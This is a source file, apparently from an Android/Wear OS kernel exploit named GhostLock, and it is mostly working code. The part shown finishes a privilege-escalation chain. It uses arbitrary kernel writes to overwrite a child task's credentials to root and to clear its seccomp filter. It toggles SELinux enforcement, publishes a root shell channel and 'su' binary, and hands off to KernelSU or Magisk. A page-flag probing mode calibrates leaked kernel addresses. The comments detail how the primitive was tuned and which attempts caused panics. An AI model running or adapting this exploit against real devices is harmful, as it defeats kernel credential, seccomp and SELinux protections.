           * walk#3 was handed init_task as its slot-0 owner.  That is the whole
           * of "second shot (fresh page) routed=0": a deterministic defect, not
           * the reclaim lottery.
           *
           * g_child_task is a real, live task that the payload itself validated
           * (W2 writes into it and the parent reads its real_cred uid), and no
           * earlier walk has used it as an owner -- which is the other half of
           * the one-owner-per-walk requirement.  g_leaked_current has likewise
           * only ever sat at pool index 6, past every owner pair handed out. */
          uintptr_t o0 = g_child_task ? g_child_task : (uintptr_t)SLIDE_INIT_TASK;
          uintptr_t o1 = g_leaked_current ? g_leaked_current : (uintptr_t)SLIDE_INIT_TASK;
          if (o0 == o1) o1 = (uintptr_t)SLIDE_INIT_TASK;
          set_route_owners(o0, o1);
          pr_warning("W2 second owners: pool DEGENERATE (count=%d) -- using "
                     "child_task/leaked_current instead of init_task\n",
                     g_owner_count);
        }
        /* Verified, not blind: the parent reads the child's real_cred uid out
         * of /proc/<child>/status (see verify_realcred_stage). */
        struct realcred_ctx rc;
        rc.pid = child;
        rc.before = realcred_uid_of(child);
        pr_info("second shot (fresh page): child real_cred uid before = %d\n",
                rc.before);
        int r2 = retry_write_stage("W2: real_cred (fresh page)",
                                   g_child_task + TASK_REAL_CRED_OFF, 2, 15, 100000,
                                   verify_realcred_stage, &rc, 0);
        pr_warning("second shot (fresh page) routed=%d (verified=%d)\n", r2,
                   verify_realcred_stage(&rc));
      }
    }
    /* SUCCESS CRITERION.
     *
     * The child's uid answer is allowed to be missing for a perfectly good
     * reason: it is inside the payload, which is the goal.  What the credential
     * pair actually needs is both stores ON THE TARGET, and each store is a
     * result the parent owns without asking anybody.  So the chain counts as
     * live when the cred store landed and -- if the fresh second shot is in use
     * -- that store landed too.  (Before this, a run whose every route won was
     * still declared "W2 failed after 15 rounds" purely because the probe went
     * unanswered: gl159, fire16.) */
    {
      int real_landed = g_last_write_routed;
      /* The route flags are the WEAK evidence (see lead_uid_is_root()); the
       * beacon's lead_uid is the strong one.  Any of them keeps the chain
       * alive, and the message now says which one it was. */
      int witnessed = lead_uid_is_root();
      int w2_ok = got_root || witnessed ||
                  (cred_landed && (!fresh_second || real_landed));
      if (!got_root && w2_ok)
        pr_success("W2: chain alive -- witness=%d route_cred=%d route_real=%d%s\n",
                   witnessed, cred_landed, real_landed,
                   witnessed ? " (independent read confirms uid 0)"
                             : " (route flags only; independent read did NOT "
                               "confirm -- treat with suspicion)");
      got_root = w2_ok;
    }
    /* Read the child's post-route uid out of its exit status (see
     * child_exit_on_alarm): the only oracle that survives a kernel-domain
     * child whose fds are all denied. */
    if (child > 0) {
      int wst = 0;
      pid_t w = waitpid(child, &wst, WNOHANG);
      for (int wi = 0; wi < 60 && w == 0; wi++) {
        usleep(250000);
        w = waitpid(child, &wst, WNOHANG);
      }
      if (w == child) {
        pr_warning("ORACLE child exit: exited=%d code=%d signalled=%d sig=%d\n",
                   WIFEXITED(wst), WIFEXITED(wst) ? WEXITSTATUS(wst) : -1,
                   WIFSIGNALED(wst), WIFSIGNALED(wst) ? WTERMSIG(wst) : 0);
      } else {
        pr_warning("ORACLE child still running (no exit status)\n");
      }
    }

    /* Chain succeeded: a root shell exists.  Restore SELinux RIGHT NOW, before
     * anything else (handoff, W3, diagnostics) -- see the block comment on
     * restore_selinux_through_root() for the 2026-10-02 hard-reset incident. */
    if (got_root) restore_selinux_through_root();

    /* PUBLISH ONLY WHAT WORKS.
     *
     * Whatever the payload put in the home directory is a claim, not a fact:
     * probe the channel from the same domain `su` runs in and, if it does not
     * answer, withdraw the artefacts so nothing fake is left behind (see
     * gl_channel_probe for the AVC evidence: the shell domain is not granted
     * sock_file write on shell_data_file, so this fails for a reason the tool
     * can neither wait out nor repair from outside). */
    if (got_root) {
      /* Probe the FILE channel first: it is the shape that survives enforcing,
       * and it answers in ~50 ms, whereas the socket probe below would wait out
       * its whole timeout for a connect() the policy is going to refuse. */
      int rc = gl_file_client(g_home_dir, "id -u", 0);
      if (rc == 0) {
        pr_success("root channel USABLE via the file channel (%s/.glreq -> "
                   ".glout); `su` will work in this and the enforcing state\n",
                   g_home_dir);
      } else if (gl_channel_probe(g_sock_path, 5000) == 0) {
        pr_success("root channel USABLE via %s (permissive window)\n", g_sock_path);
      } else {
        pr_warning("NO root channel reachable (file channel rc=%d, socket "
                   "unreachable); withdrawing %s and %s so no unusable `su` is "
                   "left behind\n", rc, g_su_path, g_info_path);
        unlink(g_su_path);
        unlink(g_info_path);
      }
    }

    if (!got_root) {
      write(pipes.cmd_w, "X", 1);
      close(pipes.cmd_w); close(pipes.uid_r);
      pr_warning("W2 failed after 15 rounds\n");
      waitpid(child, NULL, WNOHANG);
      return 1;
    }
    ever_rooted = 1;
    /* rooted children never exit; chain failures park (P) */

    /* W3: clear the child's seccomp filter for the independent root shell
     * (adb/shell skips). fork() re-arms TIF_SECCOMP while mode != 0, so mode
     * must be zeroed too; do both writes back-to-back with one probe
     * (real finit_module calls trip vendor root guards).
     * tcp stamps *(target) exactly, so aim straight at thread_info.flags
     * (task+0) / seccomp.mode; only the pselect fallback needs the comm
     * probe to tell [target] from [target+8]. */
    if (!process_has_seccomp()) {
      pr_success("no app seccomp filter (adb/shell flow); skipping W3\n");
      seccomp_ok = 1;
      break;
    }

    int tcp_writes = tcp_route_selected();
    struct w3_stage_context w3_context = {
      .pipes = &pipes,
      .leaf_to_target8 = 0,
    };
    if (!tcp_writes) {
      /* a failed probe must not pick a side, guessing [target+8] would zero
       * the word before it, inside the task struct */
      if (!retry_write_stage(
              "W3-0: leaf dir", child_task + TASK_COMM_OFF, 1, 4, 50000,
              verify_leaf_dir_stage, &w3_context, 1)) {
        if (child_alive) {
          write(pipes.cmd_w, "X", 1);
          waitpid(child, NULL, WNOHANG);
          /* the next round takes over the pipe fds */
          child_alive = 0;
        }
        pr_warning("W3 leaf direction probe failed; not writing blind\n");
        continue;
      }
    }

    uintptr_t flags_target = w3_context.leaf_to_target8
      ? child_task - 8
      : child_task + TASK_THREAD_INFO_FLAGS_OFF;
    uintptr_t mode_target = w3_context.leaf_to_target8
      ? child_task + TASK_SECCOMP_OFF - 8
      : child_task + TASK_SECCOMP_OFF;

    /* W3 MODE VALUE (gl182).
     *
     * A ZERO value cannot be written by this primitive at all: util.c picks
     * the forged node's shape with `upstream_shape && write_right`, so
     *   value != 0 -> UNCONDITIONAL arm {pc=value,right=0,left=target}, whose
     *                 store is *(target) = value;
     *   value == 0 -> PeronGH's CONDITIONAL arm {pc=target-8,right=0,left=0},
     *                 which stores at `target` only when *(target) happens to
     *                 equal the node address, and at `target-8` otherwise.
     * That is exactly why W1 (value = base+0x100) and W2's second store
     * (value = init_cred) land while W3 -- which needs ZERO -- never did:
     * measured 2026-10-03 21:07 (gl181), W3 routed 12/12 while the child's own
     * beacon reported seccomp=2 on all three attempts.
     *
     * So give it a value that is non-zero (=> unconditional arm) whose LOW 4
     * BYTES ARE ZERO (=> the 4-byte int at the target becomes 0).
     * struct seccomp is { int mode; atomic_t filter_count; filter *; }, so
     * 0x100000000 writes mode = 0 and filter_count = 1 -- the normal state of
     * a task that has one filter installed.  mode == SECCOMP_MODE_DISABLED is
     * what makes secure_computing() return immediately, and it is inherited
     * across fork()/execve(), so the TIF_SECCOMP bit need not be touched for
     * this to work; that write is deliberately left alone here (single
     * variable).
     *   GHOSTLOCK_W3_MODE_VALUE=0x100000000   (0 or unset = legacy leaf write) */
    uintptr_t w3_mode_value = 0;
    {
      const char *e = getenv("GHOSTLOCK_W3_MODE_VALUE");
      if (e && *e) w3_mode_value = (uintptr_t)strtoull(e, NULL, 0);
      if (w3_mode_value)
        pr_warning("W3 mode value = 0x%016zx -> UNCONDITIONAL arm; its low 4 "
                   "bytes 0x%08x land in seccomp.mode (0 = disabled)\n",
                   (size_t)w3_mode_value, (unsigned)(w3_mode_value & 0xffffffffu));
    }

    /* ---- GHOSTLOCK_W3_AIM_DELTA / GHOSTLOCK_W3_MODE_ONLY (2026-10-08) -------
     * Two measurements, both from BFU runs with GHOSTLOCK_FAKE_SECCOMP=1 (the
     * first W3 executions this tree has ever had):
     *
     * (1) A ZERO write does not land on its nominal target.  Arm A
     *     (GHOSTLOCK_W3_MODE_VALUE=0, leaf=1) aimed straight at
     *     child_task+TASK_SECCOMP_OFF, the kpageflags witness reported HIT (the
     *     page really was ours, both writes), and the child's own beacon still
     *     said lead_seccomp=2.  So the store went NEAR the field, not INTO it --
     *     consistent with the gl182 note that the value==0 arm stores at
     *     target-8.  The compensation for exactly this already exists
     *     (w3_context.leaf_to_target8) but it is only probed when
     *     !tcp_route_selected(), and on this device tcp_route_selected() is true,
     *     so the probe is SKIPPED and W3 always aims 8 bytes off.
     *     AIM_DELTA moves both targets by a signed byte count so the direction
     *     can be settled by measurement instead of by argument (+8 and -8 are
     *     the two candidates, and a W3 failure costs no panic).
     *
     * (2) A NON-ZERO value is not free either.  Arm B (W3_MODE_VALUE=0x100000000,
     *     leaf=0 -> the unconditional arm *(target)=value) hit our page and then
     *     died in the erase's relink:
     *         Unable to handle kernel WRITE to read-only memory at
     *         virtual address 0000000100000000 ; pc : rb_erase+0x140
     *     -- the faulting ADDRESS is the value we wrote, i.e. `value` is used as
     *     a POINTER in that relink.  W1 is safe only because value = base+0x100
     *     points into our own sprayed page; 0x100000000 points at nothing.
     *     So the non-zero trick is a dead end for W3 and the fix has to be the
     *     zero write with the right aim.
     *
     * MODE_ONLY skips the TIF_SECCOMP write, which the gl182 note already says is
     * unnecessary ("the TIF_SECCOMP bit need not be touched for this to work")
     * and which is the more dangerous of the two: it aims a zero write at
     * thread_info.flags.  One variable at a time. */
    long w3_aim = 0;
    {
      const char *e = getenv("GHOSTLOCK_W3_AIM_DELTA");
      if (e && *e) w3_aim = strtol(e, NULL, 0);
    }
    int w3_mode_only = 0;
    {
      const char *e = getenv("GHOSTLOCK_W3_MODE_ONLY");
      if (e && *e && strcmp(e, "0") != 0) w3_mode_only = 1;
    }
    if (w3_aim) {
      flags_target = (uintptr_t)((long)flags_target + w3_aim);
      mode_target = (uintptr_t)((long)mode_target + w3_aim);
      pr_warning("W3 aim delta %+ld -> flags=0x%016zx mode=0x%016zx\n", w3_aim,
                 (size_t)flags_target, (size_t)mode_target);
    }
    if (w3_mode_only) pr_warning("W3 mode-only: TIF_SECCOMP write skipped\n");

    for (int attempt = 1; attempt <= 6; attempt++) {
      pr_info("W3: TIF_SECCOMP+mode attempt %d/6\n", attempt);
      if (attempt == 1) {
        slab_drain();
      } else {
        /* A retry sprays a NEW page, so it also needs owners that have not been
         * walked yet: a walk rewrites its owner's PI tree in place, and reusing
         * one dies at rt_mutex_adjust_prio_chain+0xfa8 dereferencing the earlier
         * walk's stale waiter.  Measured 2026-10-03 18:00 (run12): attempt 1's
         * two writes both routed, verification missed, and attempt 2 -- which
         * still held owners consumed by attempt 1 -- panicked at exactly +0xfa8
         * with x9/x11 = 0x253a0000573f6000 (a leaked-mm_struct-shaped value).
         * gl_build_owner_pool() resets g_walk_seq, so this hands the retry a
         * fresh set. */
        gl_build_owner_pool();
      }
      int routed = 1;
      if (!w3_mode_only) {
        routed = do_one_write(flags_target, "W3: TIF_SECCOMP", 1, 1);
        if (!routed) {
          pr_warning("W3 attempt %d route failed; backing off\n", attempt);
          usleep(100000);
          continue;
        }
        usleep(50000);
      }
      /* The override is scoped to this one call (see the note above); the W2
       * role-swap paths also use g_fake_right_override, so do not leak it. */
      uintptr_t ov_saved = g_fake_right_override;
      if (w3_mode_value) g_fake_right_override = w3_mode_value;
      routed = do_one_write(mode_target, "W3: seccomp mode", 1,
                            w3_mode_value ? 0 : 1);
      g_fake_right_override = ov_saved;
      if (!routed) {
        pr_warning("W3 attempt %d mode route failed; backing off\n", attempt);
        usleep(100000);
        continue;
      }
      usleep(50000);
      int st = 0;
      if (waitpid(child, &st, WNOHANG) == child) {
        pr_warning("W3 lost the child (status=0x%x); chain will retry\n", st);
        child_alive = 0;
        break;
      }
      /* The beacon is checked FIRST: it is the only witness that still works
       * once the child is rooted, which is always the case here. */
      if (verify_child_seccomp_beacon(NULL) ||
          verify_seccomp_probe_stage(&w2_context)) {
        seccomp_ok = 1;
        break;
      }
      usleep(50000);
    }

    if (!seccomp_ok) {
      pr_warning("W3 seccomp clear failed; ksud late-load will likely stay blocked\n");
      continue; /* respawn and redo the chain */
    }
    pr_success("child seccomp fully bypassed (forked workers run filter-free)\n");
    break;
  }

  if (!seccomp_ok)
    pr_warning("W3 seccomp bypass failed after 3 chain rounds; ksud late-load will likely stay blocked\n");

  /* Pre-dispatch settle -- upstream dev: handoff.pre_dispatch_settle_ms = 2000.
   * "Too short may dispatch before privilege/SELinux state settles"; upstream's
   * own comment records that dispatching immediately made init exit during
   * policy recovery and the device panicked.  MUST stay before the first 'G'. */
  sleep(2);
  TIMER("exploit complete");
  if (!ever_rooted) {
    pr_error("w2 never rooted a child\n");
    return 1;
  }
  if (child_alive) {
    if (write(pipes.cmd_w, "G", 1) != 1)
      pr_warning("failed to start root shell (child exited early)\n");
    close(pipes.cmd_w);
    waitpid(child, NULL, WNOHANG);
    if (parked_cmd_w >= 0) close(parked_cmd_w);
  } else if (parked_child > 0) {
    if (write(parked_cmd_w, "G", 1) != 1)
      pr_warning("failed to start root shell (parked child exited)\n");
    close(parked_cmd_w);
    waitpid(parked_child, NULL, WNOHANG);
    parked_cmd_w = -1;
  } else {
    pr_warning("skipping late-load: child died during W3\n");
  }
  close(pipes.uid_r);

  int kernelsu_ready = 0;
  for (int i = 0; i < 30 && !(kernelsu_ready = kernelsu_module_loaded()); i++) {
    usleep(100000);
  }
  /* untrusted_app loses /proc/modules once enforcing is restored, so poll
   * the app-readable log for the loaded-module line (up to ~30s). */
  int ksu_log_loaded = 0;
  int ksu_log_failed = 0;
  for (int i = 0; i < 60 && !ksu_log_failed && !ksu_log_loaded; i++) {
    FILE *lf = fopen(g_ksu_log_path, "r");
    if (lf) {
      char line[256];
      while (fgets(line, sizeof(line), lf)) {
        /* Markers come from the root script.  GHOSTLOCK_HANDOFF=magisk emits
         * its own pair, so the scanner accepts both protocols. */
        if (strstr(line, "[+] KernelSU module loaded") ||
            strstr(line, "[+] kernelsu already loaded") ||
            strstr(line, "[+] magisk handoff ready"))
          ksu_log_loaded = 1;
        if (strstr(line, "[!] KernelSU module not loaded") ||
            strstr(line, "[!] magisk handoff failed") ||
            strstr(line, "[!] magisk binary missing"))
          ksu_log_failed = 1;
      }
      fclose(lf);
    }
    if (!ksu_log_failed && !ksu_log_loaded) usleep(500000);
  }
  kernelsu_ready = kernelsu_ready || ksu_log_loaded;
  /* enforcing takes the app dir away from the root script, so its log stops
   * before the restore. the state has to be read from here. */
  int enforced = 0;
  /* Upstream dev: handoff.enforce_poll_attempts=200 x interval=100ms = 20s.
   * The old 20x500ms was half the window, so a root manager still mid-recovery
   * got reported as "left permissive" -- which on dace then became permanent,
   * because with no KernelSU module nothing else re-enforces. */
  for (int i = 0; i < 200 && !(enforced = !check_selinux_off()); i++)
    usleep(100000);
  if (enforced)
    pr_success("enforcing restored\n");
  else {
    /* NOT an emergency.  Corrected 2026-10-06 (Steve): Android fully supports
     * SELinux permissive unless the firmware deliberately restricts it, so
     * enforce=0 is a normal, usable state -- do NOT tell the operator to
     * hard-reset the device for it.  (An earlier revision of this port claimed
     * that permissive leads to an audit flood / system_server watchdog loop and
     * demanded an immediate reboot; that claim was not established here and the
     * device has since been left permissive across many runs without it.)
     *
     * What IS genuinely destructive is a DIFFERENT thing and is already guarded
     * elsewhere: `selinux_state.initialized` bit0 = 0 makes every SID lookup
     * fail, so new inodes are written with no security xattr and stay
     * u:object_r:unlabeled:s0 permanently.  That is a property of the value W1
     * stores, not of permissive, and the parity gate in
     * prepare_good_kernel_page() rejects any page that would clear it. */
    pr_warning("SELinux left permissive (enforce=0).  Per this kernel/build that "
               "is a supported state and the exploit's writes still land.  "
               "No action is required.\n");
  }

  /* Fixup: permissive, load_policy, late-load. Module init re-enforces;
   * policy reload keeps it working after enforcing is back. */
  if (kernelsu_ready)
    pr_success("root manager ready (KernelSU or magisk handoff)\n");
  else if (ksu_log_failed)
    pr_warning("root manager handoff failed\n");
  else if (seccomp_ok)
    pr_warning("temporary root ready; root manager handoff pending\n");
  else
    pr_warning("temporary root ready; root manager handoff blocked (W3 seccomp clear failed)\n");
  return 0;
}

/* ---------------------------------------------------------------------------
 * --pagectl: decide whether /proc/kpageflags is usable on this unit.
 *
 * verify_payload_page() maps a leaked direct-map address to a PFN with
 *     pfn = (base - DIRECT_MAP_BASE) >> 12
 * and reads /proc/kpageflags for it.  On dace that returned the SAME value
 * (0x100000000 -- bit 32, which is not any defined KPF flag) for eleven
 * CONSECUTIVE PFNs, so either the offset is wrong or this kernel does not
 * report real per-PFN flags at all.
 *
 * This separates the two by using a page whose PFN we can get independently:
 * mmap one page, fault it in, and read its PFN from /proc/self/pagemap (root
 * only -- and pagemap PFNs are zeroed for unprivileged callers, so run this as
 * root).  If kpageflags then shows sane, per-page flags for that PFN that
 * differ from its neighbours, the file is fine and the direct-map offset is
 * what needs fixing.  If it shows the same constant, the file is unusable
 * here and the witness has to be replaced rather than calibrated.
 * ------------------------------------------------------------------------- */
static int pagectl_main(int argc, char **argv) {
  /* Optional second argument: a direct-map VA to probe (e.g. a leaked
   * task_struct from the log).  More than one candidate physical offset is
   * tried, because /proc/self/pagemap just showed memstart_addr is very likely
   * NOT zero on this unit: our own anonymous page came back with pfn 0xb8652
   * (= 3.09 GiB) while sysconf(_SC_PHYS_PAGES) claims only 1774 MiB of RAM, so
   *   pfn = (va - DIRECT_MAP_BASE) >> 12
   * is missing a constant.  A leaked task_struct MUST show KPF_SLAB, which
   * makes it the oracle for which offset is right. */
  uintptr_t probe = 0;
  if (argc > 2) probe = (uintptr_t)strtoull(argv[2], NULL, 16);
  size_t ps = (size_t)sysconf(_SC_PAGESIZE);
  if (!ps) ps = 4096;
  char *p = mmap(NULL, ps, PROT_READ | PROT_WRITE,
                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (p == MAP_FAILED) {
    pr_warning("pagectl: mmap: %m\n");
    return 1;
  }
  p[0] = 1;
  p[ps - 1] = 2;                       /* fault it in for real */
  uintptr_t va = (uintptr_t)p;
  pr_info("pagectl: va=%016zx pagesize=%zu uid=%u\n", (size_t)va, ps,
          (unsigned)getuid());

  unsigned long long pfn = 0;
  int pm = open("/proc/self/pagemap", O_RDONLY);
  if (pm < 0) {
    pr_warning("pagectl: /proc/self/pagemap: %m (needs root)\n");
  } else {
    unsigned long long e = 0;
    if (pread(pm, &e, 8, (off_t)((va >> 12) * 8)) == 8) {
      pfn = e & ((1ULL << 55) - 1);
      pr_info("pagectl: pagemap=%016llx present=%d pfn=%llx\n", e,
              (int)((e >> 63) & 1), pfn);
    } else {
      pr_warning("pagectl: pagemap read: %m\n");
    }
    close(pm);
  }

  int kf = open("/proc/kpageflags", O_RDONLY);
  int kc = open("/proc/kpagecount", O_RDONLY);
  if (kf < 0) pr_warning("pagectl: kpageflags: %m\n");
  if (kc < 0) pr_warning("pagectl: kpagecount: %m\n");
  for (int d = -1; d <= 1; d++) {
    long long q = (long long)pfn + d;
    if (q < 0) continue;
    unsigned long long f = 0, c = 0;
    if (kf >= 0) (void)pread(kf, &f, 8, (off_t)(q * 8));
    if (kc >= 0) (void)pread(kc, &c, 8, (off_t)(q * 8));
    pr_info("pagectl: pfn=%llx%c flags=%016llx count=%llu  slab=%d buddy=%d "
            "mmap=%d anon=%d uptodate=%d lru=%d chead=%d nopage=%d\n",
            (unsigned long long)q, d == 0 ? '*' : '#', f, c,
            (int)((f >> 7) & 1), (int)((f >> 10) & 1), (int)((f >> 11) & 1),
            (int)((f >> 12) & 1), (int)((f >> 3) & 1), (int)((f >> 5) & 1),
            (int)((f >> 15) & 1), (int)((f >> 20) & 1));
  }
  if (kf >= 0) close(kf);
  if (kc >= 0) close(kc);

  /* Which physical offset makes a leaked task_struct look like a slab page?
   * +0x80000==+2 GiB, +0x100000==+4 GiB as raw PFN offsets. */
  if (probe) {
    unsigned long long rel = (unsigned long long)(probe - DIRECT_MAP_BASE) >> 12;
    pr_info("pagectl: probing VA %016zx (rel pfn=%llx) under candidate "
            "physical offsets\n", (size_t)probe, rel);
    for (int k = 0; k < 3; k++) {
      /* PHYS_OFFSET on this unit is 0x40000000, verified from /proc/iomem:
       *    40000000-456fffff : System RAM   ...   80000000-bfffffff : System RAM
       *    40010000-427fffff : Kernel code        MemTotal: 1816976 kB
       * so physical RAM starts at 1 GiB (2 GiB mapped minus holes) and the
       * linear map is
       *    va = DIRECT_MAP_BASE + (phys - 0x40000000)
       * i.e. the raw PFN is ((va - DIRECT_MAP_BASE) >> 12) + 0x40000.
       * Cross-check: a leaked task_struct at ...41f34800 -> rel 0x41f34 ->
       * 0x81f34 -> phys 2.03 GiB, inside the System RAM range.  0 is kept as a
       * control (it is what the code assumed before) and 0x80000 as a second. */
      unsigned long long add = k == 0 ? 0x40000ULL
                                      : (k == 1 ? 0ULL : 0x80000ULL);
      unsigned long long q = rel + add;
      unsigned long long f = 0, c = 0;
      if (kf >= 0) (void)pread(kf, &f, 8, (off_t)(q * 8));
      if (kc >= 0) (void)pread(kc, &c, 8, (off_t)(q * 8));
      pr_info("pagectl:   +%#llx pfn=%llx flags=%016llx count=%llu slab=%d "
              "buddy=%d chead=%d ctail=%d nopage=%d -> %s\n",
              add, q, f, c, (int)((f >> 7) & 1), (int)((f >> 10) & 1),
              (int)((f >> 15) & 1), (int)((f >> 16) & 1), (int)((f >> 20) & 1),
              ((f >> 7) & 1) ? "SLAB (offset plausibly right)"
                             : ((f >> 10) & 1) ? "FREE" : "other");
    }
  }

  /* Scan a window around the corrected-offset candidate.
   *
   * A leak whose address is right must land on a real slab page; and slab
   * pages are sparse but not rare, so if this physical range is real managed
   * RAM the window must contain other KPF_SLAB pages even when our particular
   * pfn is not one.  If the whole window is empty, the RANGE is a hole and the
   * fault is in the address/offset, not in kpageflags.  That distinction is
   * what decides whether to keep fixing the mapping or to stop trusting the
   * leak's high bits. */
  if (probe) {
    unsigned long long rel = (unsigned long long)(probe - DIRECT_MAP_BASE) >> 12;
    unsigned long long bpfn = rel + 0x40000ULL;
    int nslab = 0, nfree = 0, nother = 0, shown = 0;
    if (kf >= 0) {
      for (long long d = -0x200; d <= 0x200; d++) {
        long long q = (long long)bpfn + d;
        if (q < 0) continue;
        unsigned long long f = 0;
        if (pread(kf, &f, 8, (off_t)(q * 8)) != (ssize_t)sizeof f) continue;
        if ((f >> 7) & 1) {
          nslab++;
          if (shown < 4) {
            pr_info("pagectl:   SLAB in window: pfn=%llx d=%lld\n",
                    (unsigned long long)q, d);
            shown++;
          }
        } else if ((f >> 10) & 1) {
          nfree++;
        } else if (f) {
          nother++;
        }
      }
    }
    pr_info("pagectl: scan around base pfn=%llx, d=-512..512 -> slab=%d free=%d "
            "other=%d\n", bpfn, nslab, nfree, nother);
  }

  pr_info("pagectl: if the linear map starts at DIRECT_MAP_BASE, pfn %llx "
          "would live at va=%016llx\n", pfn,
          (unsigned long long)DIRECT_MAP_BASE + (pfn << 12));
  munmap(p, ps);
  return 0;
}

/* Resolve ONLY the runtime home directory, for the modes that return from
 * main() before run_exploit() ever reaches init_runtime_paths().
 *
 * Why this exists: `--connect` is dispatched in main() and returns there, while
 * init_runtime_paths() lives inside run_exploit() -- so in `su --connect` every
 * g_* path still held its compile-time default ("/data/local/tmp") and
 * GHOSTLOCK_HOME was silently ignored.  Measured 2026-10-03 13:24 in the app
 * flow: the app set GHOSTLOCK_HOME to its device-protected files dir, the
 * payload published its file channel THERE (`file channel: fds ready ... in
 * /data/user_de/0/io.github.ghostlock.dace/files`), and the client still said
 *   gl: no live root channel in /data/local/tmp
 * The same lookup is what restore_selinux_through_root() uses to exec
 * $HOME/su, so the payload's own SELinux restore could never run in that
 * configuration -- the device stayed permissive and needed a manual reboot.
 *
 * ONLY the paths are resolved here: init_runtime_paths() also PURGES the
 * artefacts, and purging is exactly what must not happen while connecting to
 * them (it unlinks .gllive/.glpid/glroot.sock, i.e. the channel itself). */
static void resolve_home_dir_only(void) {
  const char *home = getenv("GHOSTLOCK_HOME");
  if (!home || !home[0]) home = getenv("TMPDIR");
  if (!home || !home[0]) home = "/data/local/tmp";
  snprintf(g_home_dir, sizeof(g_home_dir), "%s", home);
  size_t n = strlen(g_home_dir);
  while (n > 1 && g_home_dir[n - 1] == '/') g_home_dir[--n] = '\0';
  snprintf(g_root_script_path, sizeof(g_root_script_path),
           "%s/.ghostlock_root.sh", g_home_dir);
  snprintf(g_sock_path, sizeof(g_sock_path), "%s/glroot.sock", g_home_dir);
  snprintf(g_su_path, sizeof(g_su_path), "%s/su", g_home_dir);
  snprintf(g_info_path, sizeof(g_info_path), "%s/glroot.info", g_home_dir);
  snprintf(g_pwned_path, sizeof(g_pwned_path), "%s/.gl_pwned", g_home_dir);
  snprintf(g_hook_path, sizeof(g_hook_path), "%s/glroot.hook.sh", g_home_dir);
}

int main(int argc, char **argv) {
  /* LINE BUFFERING, unconditionally.
   *
   * Every pr_* goes through printf, and stdout here is a PIPE (the app mirrors
   * it into GHOSTLOCK_PAYLOAD_LOG) -- so the C library picks FULL buffering and
   * a run that ends in a panic loses everything printed since the last flush.
   * log_sync() = fflush+fsync exists for that, but it is only called at a few
   * points, so the collected log's tail is a FLUSH BOUNDARY, not the crash
   * point: measured 2026-10-04 20:48, where the file ended at
   * "witness: worker forked pid=8846" while the oops showed the crashing thread
   * was tid 8849 -- a tid that appears NOWHERE in the log because those lines
   * were still sitting in the stdio buffer.  Diagnosing a timing race through a
   * lossy log is how "it works sometimes" gets mistaken for luck; with _IOLBF
   * every line is one write() and the tail survives. */
  setvbuf(stdout, NULL, _IOLBF, 0);
  /* Colour only where a human is actually looking: a terminal.  Any pipe (the
   * Wear app's readLine, a harness grep, a log file) gets plain text. */
  g_ansi_on = isatty(STDOUT_FILENO) &&
              !getenv("NO_COLOR") && !getenv("GHOSTLOCK_NO_COLOR");
  /* Resolve GHOSTLOCK_HOME before any mode that returns early; see the comment
   * on resolve_home_dir_only().  run_exploit() calls it again (full form). */
  load_recipe_file();
  resolve_home_dir_only();
  /* Open the payload log directly: see gl_crit() in util.c for why the app's
   * stdout mirror is not enough to survive a panic. */
  /* See gl_log_mirror()/gl_crit() in util.c: the log is written by path, not
   * through a held fd (fd hygiene in the spray stages breaks held fds). */
  gl_log_open_from_env();

  /* `gl --connect [-c CMD]`: talk to the rooted listener instead of
   * running the exploit.  See /data/local/tmp/su. */
  if (argc > 1 && strcmp(argv[1], "--pagectl") == 0)
    return pagectl_main(argc, argv);
  if (argc > 1 && strcmp(argv[1], "--connect") == 0)
    return gl_connect_main(argc, argv);
  return run_exploit(argc, argv);
}
